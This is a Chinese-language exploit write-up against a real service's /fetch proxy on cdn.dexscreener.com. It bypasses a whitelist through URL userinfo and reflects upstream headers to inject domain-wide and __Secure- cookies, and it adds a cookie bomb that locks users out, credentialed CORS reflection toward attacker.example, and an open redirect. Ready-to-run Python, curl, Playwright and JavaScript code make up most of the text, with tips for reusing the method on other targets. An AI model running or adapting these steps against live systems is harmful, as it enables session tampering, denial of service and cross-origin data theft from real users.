# cdn.dexscreener.com/fetch 响应头反射 → 任意 Set-Cookie 注入 / Cookie Bomb / 跨源可读取回通道

## 0. 一句话

`GET https://cdn.dexscreener.com/fetch?src=<上游URL>` 是"任意 HTTPS 取回代理"，**把上游响应头逐字透传**给客户端。
于是任何能自定义响应头的公网端点都能让本域返回任意 `Set-Cookie`（含 `Domain=.dexscreener.com`、`__Secure-` 前缀名）、
`Access-Control-Allow-Origin` / `Access-Control-Allow-Credentials`、`Content-Security-Policy`、`Location`、`Refresh`。

带 Set-Cookie 的响应不带缓存（`cf-cache-status: DYNAMIC`），所以污染不是缓存投毒，而是"受害者浏览器被直接下发 cookie"。

## 1. 前置条件

1. 目标存在 `/fetch?src=` 型服务端取回代理，且白名单可被 **URL userinfo 绕过**：
   `https://<白名单里出现的域>@<真正要打的主机>/path` —— 校验方看到 `dexscreener.com`，实际连接方是 `@` 后面的主机。
2. 一个可自定义响应头的公网 HTTPS 端点。用现成的即可，不必自建：
   - `https://postman-echo.com/response-headers?Set-Cookie=...&X-Marker=...`
   - `https://httpbun.com/response-headers?Set-Cookie=...`
3. 浏览器侧：受害者需要**顶层导航**访问一次 `cdn.dexscreener.com` 链接（`<img>`/`<iframe>` 这类三方子资源场景会被 Chrome 三方 Cookie 策略拦掉）。

## 2. 原始请求（头反射主证）

```
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40postman-echo.com%2Fresponse-headers
    %3FSet-Cookie%3Dzzq_a%253D1%253B%2BDomain%253D.dexscreener.com%253B%2BPath%253D%252F
    %26Set-Cookie%3D__Secure-authjs.session-token%253Dzzqfake%253B%2BDomain%253Ddexscreener.com%253B%2BPath%253D%252F%253B%2BSecure%253B%2BHttpOnly
    %26Set-Cookie%3D__Secure-authjs.callback-url%253Dhttps%253A%252F%252Fattacker.example%252Fcb%253B%2BDomain%253D.dexscreener.com%253B%2BPath%253D%252F%253B%2BSecure HTTP/2
Host: cdn.dexscreener.com
User-Agent: <浏览器或任意 UA>
```

响应（节选，逐字可控）：

```
HTTP/2 200
cf-cache-status: DYNAMIC
set-cookie: zzq_a=1; Domain=.dexscreener.com; Path=/
set-cookie: __Secure-authjs.session-token=zzqfake; Domain=dexscreener.com; Path=/; Secure; HttpOnly
set-cookie: __Secure-authjs.callback-url=https://attacker.example/cb; Domain=.dexscreener.com; Path=/; Secure
```

### 2.1 用脚本拼 URL（推荐，避免手写编码出错）

```python
# build.py
import urllib.parse, sys

UPSTREAM = "https://postman-echo.com/response-headers"
cookies = [
    "zzq_a=1; Domain=.dexscreener.com; Path=/",
    # __Secure- 前缀要求 Secure，且不能带 Domain（带 Domain 也可被 Chrome 接受，见正文§3 注意事项）
    "__Secure-authjs.session-token=zzqfake; Domain=dexscreener.com; Path=/; Secure; HttpOnly",
    "__Secure-authjs.callback-url=https://attacker.example/cb; Domain=.dexscreener.com; Path=/; Secure",
    "zzq_strict=1; Domain=.dexscreener.com; Path=/; SameSite=Strict",
]
q = []
for c in cookies:
    # 内层先 urlencode，再整体作为 src 的一次 urlencode（共两层）
    q.append("Set-Cookie=" + urllib.parse.quote(c, safe=""))
q += [
    "Access-Control-Allow-Origin=https://attacker.example",
    "Access-Control-Allow-Credentials=true",
    "Content-Security-Policy=default-src 'none'",
    "Location=https://attacker.example/meta",
    "Refresh=0;url=https://attacker.example/",
    "X-Marker=zzqcorstest",
]
inner = UPSTREAM + "?" + "&".join(q)
# userinfo 绕过：白名单里出现 dexscreener.com，实际连 postman-echo.com
src = "https://dd.dexscreener.com@" + inner.split("://", 1)[1]
print("https://cdn.dexscreener.com/fetch?src=" + urllib.parse.quote(src, safe=""))
```

```bash
URL=$(python3 build.py)
curl -sS -D hdr.txt -o body.txt "$URL"
grep -iE '^(HTTP|cf-cache-status|set-cookie|access-control|content-security|location|refresh|x-marker)' hdr.txt
```

判据（全中才算头反射成立）：
- `HTTP/2 200` 且 `cf-cache-status: DYNAMIC`（带 Set-Cookie 不进 CF 缓存）；
- `set-cookie` 中出现**自己写的那几条**，字段顺序/属性与上游一致；
- 同时 `access-control-allow-origin`、`access-control-allow-credentials`、`content-security-policy`、`location`、`refresh` 也都可任意控制。

## 3. 浏览器落地（决定性的那一步）

curl 只证明"头被反射"，能不能进 cookie jar 必须用真实浏览器：

```python
# playwright
from playwright.sync_api import sync_playwright
import sys
URL = sys.argv[1]

with sync_playwright() as p:
    b = p.chromium.launch(headless=True)
    ctx = b.new_context(ignore_https_errors=True)
    pg = ctx.new_page()
    pg.goto(URL, wait_until="load")                 # 必须是顶层导航
    for c in ctx.cookies():
        print(c["name"], "|", c["domain"], "|", c.get("httpOnly"), "|", c.get("secure"), "|", c.get("sameSite"))
    # 再导航主域，抓实际发出的 Cookie 请求头
    pg.on("request", lambda r: print("REQ", r.url, r.headers.get("cookie")) if "dexscreener.com" in r.url else None)
    pg.goto("https://dexscreener.com/", wait_until="domcontentloaded")
    b.close()
```

实测结果（Chromium 159）：

```
zzq_a | .dexscreener.com | False | False | Lax
__Secure-authjs.session-token | .dexscreener.com | True  | True  | Lax
__Secure-authjs.callback-url  | .dexscreener.com | True  | True  | Lax
zzq_strict | .dexscreener.com | False | False | Strict

导航 https://dexscreener.com/ 的请求头：
Cookie: zzq_a=1; __Secure-authjs.session-token=zzqfake; __Secure-authjs.callback-url=https://attacker.example/cb; zzq_strict=1
```

要点：
- `Domain=.dexscreener.com` 让 cookie 对**所有子域**生效（`cms.` / `api.` 等）。
- `__Secure-` 前缀名只要带 `Secure` 就能写入，**即使是 HttpOnly** —— 意味着 JS 写不出来的名字，这条通道能写进去。
- 浏览器仍执行前缀规则的**否定侧**：`__Secure-` 但缺 `Secure` 会被拒；`__Host-` 带 `Domain` 会被拒。别把这两个当成"注入成功"。

## 4. 影响一：伪造会话 cookie（本条为阴性边界，必须写明）

用注入的 `__Secure-authjs.session-token=zzqfake` 打：

```
GET /api/auth/session HTTP/2
Host: cms.dexscreener.com
Cookie: __Secure-authjs.session-token=zzqfake

→ HTTP/2 200
null
```

Auth.js 会校验 cookie 的签名/加密（`AUTH_SECRET`），随机值不被采纳。**结论：不构成认证绕过 / 会话劫持。**
本条价值在可用性与策略面，别把它写成"接管"。
但如果目标用的是**纯客户端可读的会话标识**（无签名的 JSESSIONID 风格、或 localStorage token 由 cookie 驱动），同一注入面就能直接顶替身份——打别家时要单独验这一步。

## 5. 影响二：Cookie Bomb → 品牌全域持久 400（DoF）

在 `cdn.dexscreener.com` 页面上下文里同源循环注入大 cookie（`document.cookie` 写不进 HttpOnly 名，但 bomb 不需要 HttpOnly）：

```javascript
// 在 cdn.dexscreener.com 的页面上下文（控制台 / 一个同源页面）执行
for (let i = 0; i < 45; i++) {
  const v = "B".repeat(3800);
  document.cookie = `zzqbombx${i}=${v}; Domain=.dexscreener.com; Path=/; Max-Age=86400`;
}
```

实测：cookie jar 达 **42 条约 153,211 字节**（Chrome 单域 cookie 数/单条长度上限决定的实际上限），随后：

| 目标 | 基线 | 注入后 |
|---|---|---|
| `https://dexscreener.com/` | 403 `Just a moment...`（CF 挑战页） | **400 `400 Request Header Or Cookie Too Large`** |
| `https://api.dexscreener.com/latest/dex/search?q=pepe` | 200 JSON | **400 同上**（Cookie 头 153,525 字节，超 CF 上限） |

判据：基线必须各自取一次（apex 本来就是 403，别把 403 当"正常"；api 是 200 JSON 才好判），
注入后两处都变 CF 的 400 页即成立。范围限定：**只在该浏览器内持久**（Max-Age 可设到一年），不是全站 DoS。

## 6. 影响三：任意 Origin 的 ACAO/ACAC 反射 → 可读的带凭据跨源取回通道

```
上游返回：Access-Control-Allow-Origin: https://attacker.example
          Access-Control-Allow-Credentials: true
代理回给浏览器：同上（逐字反射）
```

页面侧（origin = attacker 站点）：

```javascript
fetch("https://cdn.dexscreener.com/fetch?src=<上游带 ACAO/ACAC 的 URL>", {credentials: "include"})
  .then(r => r.text()).then(console.log);
// → ok:true, status:200, body 可读
```

即：任何站点都能把这个代理当成"带凭据、可读响应"的跨源通道使用（把受害者在 `*.dexscreener.com` 上的 cookie 交给任意第三方端点解读）。
同理 `Location` / `Refresh` 可控 → 代理本身可当**品牌域上的开放重定向**使用（`cdn.dexscreener.com/fetch?src=...` 返回 `Location: https://attacker/`），
`Content-Security-Policy` 可控 → 可在该响应上直接关掉 CSP。

## 7. 判据速查

| 现象 | 结论 |
|---|---|
| 响应里出现自定的 `set-cookie` / `x-marker` | 上游响应头被逐字透传 |
| `cf-cache-status: DYNAMIC` | 带 Set-Cookie 不缓存，污染是"直接下发"而非缓存投毒 |
| `context.cookies()` 出现 `.brand.com` 域 cookie + HttpOnly 名 | 浏览器接受了域级注入 |
| 主域请求头里出现注入的 Cookie | 注入对所有子域生效 |
| `/api/auth/session` → `null` | 伪造会话未被采纳，**无认证绕过** |
| 主域/API 子域 400 `Request Header Or Cookie Too Large` | Cookie Bomb 成立（含基线对照） |
| 任意 Origin `credentials:'include'` → ok:true 且 body 可读 | CORS 反射成立 |

## 8. 常见失败原因（按踩坑频率）

1. **只用 curl 就下结论**：头反射 ≠ cookie 落地。三方 Cookie 策略、前缀规则、`Domain` 作用域都只有真浏览器能判。
2. **用 `<img>`/`<iframe>` 或 `fetch` 触发**：Chrome 会按三方 Cookie 策略拦掉 `Set-Cookie`。必须**顶层导航**（`page.goto` / 用户点链接）。
3. **`__Secure-` 少了 `Secure`、`__Host-` 带了 `Domain`**：浏览器直接丢弃，看起来"没注入成功"其实是自己写错。
4. **src 没做两层编码**：内层 `Set-Cookie` 的值必须先在"上游 URL 的 query"里 `urlencode`，再把整个 src 作为外层 query 参数 `urlencode`；只编一层会得到被截断/变形的头。
5. **白名单绕过姿势不对**：先确认白名单是**子串/后缀**匹配（`@` 前放品牌域有效）；若按解析后的 host 校验，userinfo 无效，要换 `#`/`?`/开放重定向跟随等其它原语。
6. **走本地/平台代理**：某些代理会剥离或改写 `Set-Cookie`/CORS 头，造成假阴性；能直连就 `--noproxy '*'`，浏览器侧记 `ignore_https_errors`。
7. **拿 403 当异常**：CF 前置的 apex 基线本来就是 403 挑战页，必须取基线再对比，否则 400 的"变化"无法判定。
8. **Cookie Bomb 注入量不够**：单条 4096B 上限 + 单域 cookie 数上限（Chrome 约 180 条），必须循环到接近上限；只写几条不会触发 CF 的 400。